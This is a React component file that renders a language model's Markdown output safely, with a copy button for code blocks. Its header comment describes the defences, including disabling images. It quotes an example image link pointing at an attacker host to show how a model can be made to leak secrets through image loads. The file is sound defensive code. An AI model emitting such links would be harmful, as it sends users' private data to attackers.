"use client";

import { memo, useState } from "react";
import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { Check, Copy } from "lucide-react";

/**
 * Safe Markdown renderer for model output.
 *  - Raw HTML is NOT rendered (react-markdown escapes it; no rehype-raw).
 *  - Dangerous URL schemes (javascript:, data:, ...) are stripped by the
 *    default urlTransform.
 *  - Images are disabled entirely: a classic LLM data-exfiltration trick is to
 *    make the model emit ![x](https://attacker/?q=<secret>) so the browser
 *    leaks data when it loads the image.
 */

function CodeBlock({ children, language }: { children: string; language?: string }) {
  const [copied, setCopied] = useState(false);
  return (
    <div className="group/code relative my-3 overflow-hidden rounded-xl border border-ink-600 bg-ink-950">
      <div className="flex items-center justify-between border-b border-ink-700 px-3 py-1.5">
        <span className="font-mono text-[0.68rem] uppercase tracking-wider text-slate-500">{language || "text"}</span>
        <button
          type="button"
          onClick={async () => {
            await navigator.clipboard?.writeText(children);
            setCopied(true);
            setTimeout(() => setCopied(false), 1500);
          }}
          className="flex items-center gap-1 rounded px-1.5 py-0.5 text-[0.7rem] text-slate-400 hover:bg-ink-700 hover:text-white"
          aria-label="Copy code"
        >
          {copied ? <Check className="h-3.5 w-3.5 text-neon-400" /> : <Copy className="h-3.5 w-3.5" />}
          {copied ? "Copied" : "Copy"}
        </button>
      </div>
      <pre className="overflow-x-auto p-3 font-mono text-[0.82rem] leading-relaxed text-neon-200">
        <code>{children}</code>
      </pre>
    </div>
  );
}

const components: Components = {
  pre: ({ children }) => <>{children}</>,
  code: ({ className, children }) => {
    const text = String(children ?? "");
    const match = /language-([\w-]+)/.exec(className ?? "");
    const isBlock = Boolean(match) || text.includes("\n");
    if (!isBlock) return <code>{children}</code>;
    return <CodeBlock language={match?.[1]}>{text.replace(/\n$/, "")}</CodeBlock>;
  },
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  ),
};

export const Markdown = memo(function Markdown({ content }: { content: string }) {
  return (
    <div className="prose-chat">
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components} disallowedElements={["img"]} unwrapDisallowed>
        {content}
      </ReactMarkdown>
    </div>
  );
});
